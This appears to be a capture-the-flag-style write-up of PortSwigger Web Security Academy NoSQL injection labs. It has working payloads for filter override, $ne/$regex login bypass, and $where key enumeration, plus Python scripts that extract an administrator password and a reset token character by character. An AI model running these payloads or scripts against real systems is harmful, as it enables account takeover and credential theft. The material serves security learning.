# NoSQL Injection — PortSwigger Web Security Academy

![nosql-injection](images/overview/nosql-injection.png)

﷽

## Concept

In SQL's world a query is a sentence you break out of. In MongoDB's world a query is a shape — an object with keys and operators nestled inside it. Apps that pour request data straight into that shape are not handing you a string with a hole in it; they are handing you the mold itself, and the database obligingly obeys whatever structure you pour in.

- **Syntax injection** is the SQLi cousin: a `'` slips out of the query string, `+` rides along encoded as `%2b` so it is not swallowed as a space, and boolean probes (`&&` / `||`) confirm something is listening.
- **Operator injection** skips the breakout entirely. Where the app expects a plain value, JSON lets you offer an instruction instead — `{"$ne": null}` does not compare the password, it declares "anything but empty," and login checks built on equality quietly dissolve.
- **Extraction** follows the same patient rhythm as blind SQLi anywhere: fence the length in first, then walk the password one character at a time, by boolean oracle, `$regex` anchors, or `$where` comparisons.
- **Fix:** typed, parameterized queries; operator objects refused at the border; schema validation on everything the user sends. String-built queries are an engraved invitation.

---

<details>
<summary>1. Detecting NoSQL injection</summary>

**What I did:**

1. Open the lab and select the **Gifts** category.
2. Send `/filter?category=Gifts` to **Repeater**.
3. `category=Gifts'` → error response.
4. `category=Gifts'+'` → still error. URL-encode as `category=Gifts'%2b'` → normal page.
5. `category=Gifts' && 0 && 'x` (false) then `category=Gifts' && 1 && 'x` (true).
6. Override the filter with `category=Gifts'||1||'`.
7. All products (including unreleased) are displayed.

**Why it worked:** A `'` breaks the MongoDB query string. With `+` URL-encoded as `%2b`, the condition `'||1||'` is always true, so the category filter is overridden and unreleased products are shown.

**Screenshots:**

![Lab open](images/01-detecting-nosql-injection/01-open.png)

![Shop — Gifts category filter](images/01-detecting-nosql-injection/02-open-gift-parameter.png)

![Burp — send /filter request to Repeater](images/01-detecting-nosql-injection/03-send-to-repeater.png)

![Repeater — test single quote (category=Gifts')](images/01-detecting-nosql-injection/04-test-single-quote.png)

![Repeater — test '+' comment (category=Gifts'+')](images/01-detecting-nosql-injection/05-test-plus-comment.png)

![Repeater — URL-encode '+' as %2b](images/01-detecting-nosql-injection/06-url-encode-plus.png)

![Repeater — false boolean condition (' && 0 && 'x)](images/01-detecting-nosql-injection/07-false-boolean-condition.png)

![Repeater — URL-encode the boolean payload](images/01-detecting-nosql-injection/08-url-encode-payload.png)

![Repeater — true boolean condition returns results](images/01-detecting-nosql-injection/09-true-boolean-condition.png)

![Repeater — always-true payload ('||1||')](images/01-detecting-nosql-injection/10-always-true-payload.png)

![Burp — open response in browser](images/01-detecting-nosql-injection/11-open-response-in-browser.png)

![Burp — copy response URL to browser](images/01-detecting-nosql-injection/12-copy-response-url.png)

![all products displayed](images/01-detecting-nosql-injection/13-completed.png)

</details>

---

<details>
<summary>2. Exploiting NoSQL operator injection to bypass authentication</summary>

**What I did:**

1. Log in as `wiener:peter`, send `POST /login` to **Repeater**.
2. Body: `{"username":"wiener","password":"peter"}`.
3. Inject operators: `{"username":{"$regex":"w"},"password":{"$ne":""}}` → `Location: /my-account?id=wiener`.
4. Target admin: `{"username":{"$regex":"ad"},"password":{"$ne":""}}`.
5. Right-click response → **Show response in browser**.
6. Logged in as `administrator`.

**Why it worked:** The JSON login body accepts operator objects instead of plain strings: `$regex` matches a username prefix and `$ne` matches any password value, so authentication succeeds without knowing the password.

**Screenshots:**

![Lab open](images/02-exploiting-nosql-operator-injection-bypass-authentication/01-open.png)

![My Account — logged in as wiener](images/02-exploiting-nosql-operator-injection-bypass-authentication/02-login-as-wiener.png)

![Burp — send login request to Repeater](images/02-exploiting-nosql-operator-injection-bypass-authentication/03-send-login-to-repeater.png)

![Repeater — login response Location shows wiener](images/02-exploiting-nosql-operator-injection-bypass-authentication/04-response-location-wiener.png)

![Repeater — $regex 'w' + $ne matches wiener](images/02-exploiting-nosql-operator-injection-bypass-authentication/05-regex-w-ne-returns-wiener.png)

![Repeater — $regex 'a' returns unexpected records](images/02-exploiting-nosql-operator-injection-bypass-authentication/06-regex-a-unexpected-records.png)

![Repeater — $regex 'ad' returns administrator](images/02-exploiting-nosql-operator-injection-bypass-authentication/07-regex-ad-returns-admin.png)

![Repeater — redirect response for admin session](images/02-exploiting-nosql-operator-injection-bypass-authentication/08-response-redirect-admin.png)

![Burp — show response in browser](images/02-exploiting-nosql-operator-injection-bypass-authentication/09-open-response-in-browser.png)

![logged in as administrator](images/02-exploiting-nosql-operator-injection-bypass-authentication/10-completed-admin-login.png)

</details>

---

<details>
<summary>3. Exploiting NoSQL injection to extract data</summary>

**What I did:**

1. Log in as `wiener:peter`, open **My account**, send the user lookup to **Repeater**.
2. Set `user=administrator` to see the leaked role.
3. `user=administrator'` → error.`user=administrator'%2b'` → normal.
4. Length: `user=administrator'+%26%26+this.password.length+>+1+||+'a'%3d%3d'b` (true), `>+8` (false) → length 8.
5. Chars: `user=administrator'+%26%26+this.password[0]%3d%3d'w+||+'a'%3d%3d'b` → `w`, then `[1]=l`, `[2]=n`, `[3]=p`, `[4]=q`, `[5]=p`, `[6]=h`, `[7]=m`.
6. Password = `wlnpqphm`.
7. Log in as `administrator`.

**Why it worked:** The lookup response changes depending on a true/false JavaScript condition (`this.password[N]=='x'`), giving a boolean oracle to extract the password length first, then each character.

**Code — Python (`exploit-nosql-injection-to-extract-data.py`):**

```python
import requests
import string
import urllib.parse

URL = "https://0aa3005c03c734b880a20d92003c00a6.web-security-academy.net/user/lookup"

COOKIES = {
    "session": "Fi366QGOq8168ec11A8dD0nyBWZEpC4a"
}

HEADERS = {
    "User-Agent": "Mozilla/5.0",
    "Accept": "*/*"
}

CHARSET = string.ascii_lowercase + string.digits

def check(payload):
    response = requests.get(
        URL,
        params={"user": payload},
        cookies=COOKIES,
        headers=HEADERS
    )
    return response.status_code == 200 and "administrator" in response.text

def extract_password():
    password = ""

    for length in range(1, 65):
        payload = f"administrator' && this.password.length == {length} || 'a'=='b"

        if check(payload):
            print(f"[+] Password length: {length}")
            break
    else:
        print("[-] Password length not found")
        return

    for index in range(length):
        for char in CHARSET:
            payload = (
                f"administrator' && "
                f"this.password[{index}] == '{char}' || 'a'=='b"
            )

            if check(payload):
                password += char
                print(f"[+] {index}: {char} | {password}")
                break
        else:
            print(f"[-] Character at index {index} not found")
            return

    print(f"\n[+] Password: {password}")

if __name__ == "__main__":
    extract_password()
```

**Screenshots:**

![Lab open](images/03-exploiting-nosql-injection-extract-data/01-open.png)

![My Account — logged in as wiener](images/03-exploiting-nosql-injection-extract-data/02-login-wiener-my-account.png)

![Burp — user lookup request for wiener](images/03-exploiting-nosql-injection-extract-data/03-user-lookup-wiener-request.png)

![Repeater — lookup administrator returns user details](images/03-exploiting-nosql-injection-extract-data/04-lookup-administrator-response.png)

![Repeater — single quote causes error](images/03-exploiting-nosql-injection-extract-data/05-single-quote-error.png)

![Repeater — URL-encoded '+' restores valid response](images/03-exploiting-nosql-injection-extract-data/06-url-encoded-plus-bypass.png)

![Repeater — false boolean condition returns no user](images/03-exploiting-nosql-injection-extract-data/07-false-boolean-condition.png)

![Repeater — true boolean condition returns administrator](images/03-exploiting-nosql-injection-extract-data/08-true-boolean-condition.png)

![Repeater — test password length > 1](images/03-exploiting-nosql-injection-extract-data/09-password-length-greater-than-1.png)

![Intruder — Sniper setup for password length](images/03-exploiting-nosql-injection-extract-data/10-intruder-password-length-setup.png)

![Intruder — password length results](images/03-exploiting-nosql-injection-extract-data/11-intruder-password-length-results.png)

![Intruder — password length match response](images/03-exploiting-nosql-injection-extract-data/12-password-length-match-response.png)

![Intruder — password length no-match response](images/03-exploiting-nosql-injection-extract-data/13-password-length-no-match-response.png)

![Repeater — test password character at index 0](images/03-exploiting-nosql-injection-extract-data/14-test-password-char-index-0.png)

![Intruder — Cluster bomb positions](images/03-exploiting-nosql-injection-extract-data/15-cluster-bomb-positions.png)

![Intruder — Cluster bomb charset payload](images/03-exploiting-nosql-injection-extract-data/16-cluster-bomb-charset-payload.png)

![Intruder — select Cluster bomb attack type](images/03-exploiting-nosql-injection-extract-data/17-select-cluster-bomb-attack.png)

![Python — extraction script (part 1)](images/03-exploiting-nosql-injection-extract-data/18-python-extraction-script.png)

![Python — extraction script (part 2)](images/03-exploiting-nosql-injection-extract-data/19-python-extraction-script-part-2.png)

![Python — script output extracts password](images/03-exploiting-nosql-injection-extract-data/20-python-script-output-password.png)

![Intruder — character extraction results](images/03-exploiting-nosql-injection-extract-data/21-intruder-char-extraction-results.png)

![Login — as administrator](images/03-exploiting-nosql-injection-extract-data/22-login-as-administrator.png)

![logged in as administrator](images/03-exploiting-nosql-injection-extract-data/23-completed-administrator.png)

</details>

---

<details>
<summary>4. Exploiting NoSQL operator injection to extract unknown fields</summary>

**What I did:**

1. Send the `carlos` login to **Repeater**. Body `{"username":"carlos","password":{"$ne":"test"},"$where":"0"}` → `Invalid username or password`.
2. `$where":"1"` → account locked (injection works).
3. Enumerate keys with `Object.keys(this)[N].match(...)` → `_id`, `username`, `password`, `email`, `changePwd`.
4. Brute-force the token: `this.changePwd.match('^.{N}a.*')` → `changePwd = c878182c04b6387f`.
5. Open `/forgot-password?changePwd=c878182c04b6387f`, set a new password.
6. Log in as `carlos`.

**Why it worked:** `$where` executes JavaScript for each document. `Object.keys(this)` reveals hidden fields such as `changePwd`, and boolean matching extracts the reset token character by character.

**Code — Python:**

`exploit-nosql-operator-injection-to-extract-unknown-fields-object-keys.py`:

```python
#!/usr/bin/env python3
import re
import string
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

URL = "https://0a15008a04a7e85680728a1d00400087.web-security-academy.net/login"
COOKIE = {"session": "Jdhkvf2nza8PiGWgmb9kaPBEsZju55Vj"}
CHARSET = string.ascii_letters + string.digits + "_-"

def is_true(r):
    if r.status_code in (301, 302, 303, 307, 308):
        return True
    return "invalid username or password" not in r.text.lower()

s = requests.Session()
s.verify = False
s.headers.update({"Content-Type": "application/json"})
s.cookies.update(COOKIE)

for idx in range(6):
    name = ""
    for pos in range(30):
        hit = None
        for ch in CHARSET:
            payload = {
                "username": "carlos",
                "password": {"$ne": "test"},
                "$where": f"Object.keys(this)[{idx}].match('^.{{{pos}}}{re.escape(ch)}.*')",
            }
            if is_true(s.post(URL, json=payload, allow_redirects=False, timeout=10)):
                hit = ch
                name += ch
                print(f"\rkey[{idx}] = {name}", end="", flush=True)
                break
        if not hit:
            break
    print(f"\rkey[{idx}] = {name or '-'}")
```

`exploit-nosql-operator-injection-to-extract-unknown-fields-length-hidden-token.py`:

```python
#!/usr/bin/env python3
import re
import string
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

URL = "https://0a15008a04a7e85680728a1d00400087.web-security-academy.net/login"
COOKIE = {"session": "Jdhkvf2nza8PiGWgmb9kaPBEsZju55Vj"}
FIELD = "changePwd"
CHARSET = string.ascii_letters + string.digits

def is_true(r):
    if r.status_code in (301, 302, 303, 307, 308):
        return True
    return "invalid username or password" not in r.text.lower()

s = requests.Session()
s.verify = False
s.headers.update({"Content-Type": "application/json"})
s.cookies.update(COOKIE)

# length
length = None
for i in range(1, 51):
    payload = {
        "username": "carlos",
        "password": {"$ne": "test"},
        "$where": f"this.{FIELD}.match('^.{{{i}}}$')",
    }
    if is_true(s.post(URL, json=payload, allow_redirects=False, timeout=10)):
        length = i
        break
print(f"length = {length}")

if not length:
    exit(1)

# value
val = ""
for pos in range(length):
    for ch in CHARSET:
        payload = {
            "username": "carlos",
            "password": {"$ne": "test"},
            "$where": f"this.{FIELD}.match('^.{{{pos}}}{re.escape(ch)}.*')",
        }
        if is_true(s.post(URL, json=payload, allow_redirects=False, timeout=10)):
            val += ch
            print(f"\r{FIELD} = {val}", end="", flush=True)
            break
    else:
        val += "?"
print(f"\n{FIELD} = {val}")
```

**Screenshots:**

![Lab open](images/04-exploiting-nosql-operator-injection-unknown-fields/01-open.png)

![Burp — send carlos login to Repeater](images/04-exploiting-nosql-operator-injection-unknown-fields/02-send-login-carlos-repeater.png)

![Repeater — $where false → invalid credentials](images/04-exploiting-nosql-operator-injection-unknown-fields/03-where-false-invalid-credentials.png)

![Repeater — $where true → account locked](images/04-exploiting-nosql-operator-injection-unknown-fields/04-where-true-account-locked.png)

![Forgot password — submit carlos](images/04-exploiting-nosql-operator-injection-unknown-fields/05-forgot-password-carlos.png)

![Password reset — email confirmation](images/04-exploiting-nosql-operator-injection-unknown-fields/06-reset-email-confirmation.png)

![Python — enumerate keys, extract changePwd token](images/04-exploiting-nosql-operator-injection-unknown-fields/07-enumerate-keys-extract-changepwd-token.png)

![Burp — use changePwd token in forgot-password](images/04-exploiting-nosql-operator-injection-unknown-fields/08-use-changepwd-token-forgot-password.png)

![Set new password — carlos](images/04-exploiting-nosql-operator-injection-unknown-fields/09-set-new-password-carlos.png)

![Login — carlos with new password](images/04-exploiting-nosql-operator-injection-unknown-fields/10-login-carlos-new-password.png)

![logged in as carlos](images/04-exploiting-nosql-operator-injection-unknown-fields/11-completed-carlos.png)

</details>

---

<details>
<summary>5. NoSQL injection — time-based</summary>

**What I did:**

1. Send `$where` with a sleep/delay → response delayed (~5s observed), confirming injection through timing alone.

**Why it worked:** when neither content nor status codes change, response time still encodes the boolean answer.

**Screenshots:**

![Time-based test — wait response sleep 5000](images/05-time-based/01-wait-response-sleep-5000.png)

![Response delay — 5184ms](images/05-time-based/02-response-delay-5184ms.png)

</details>
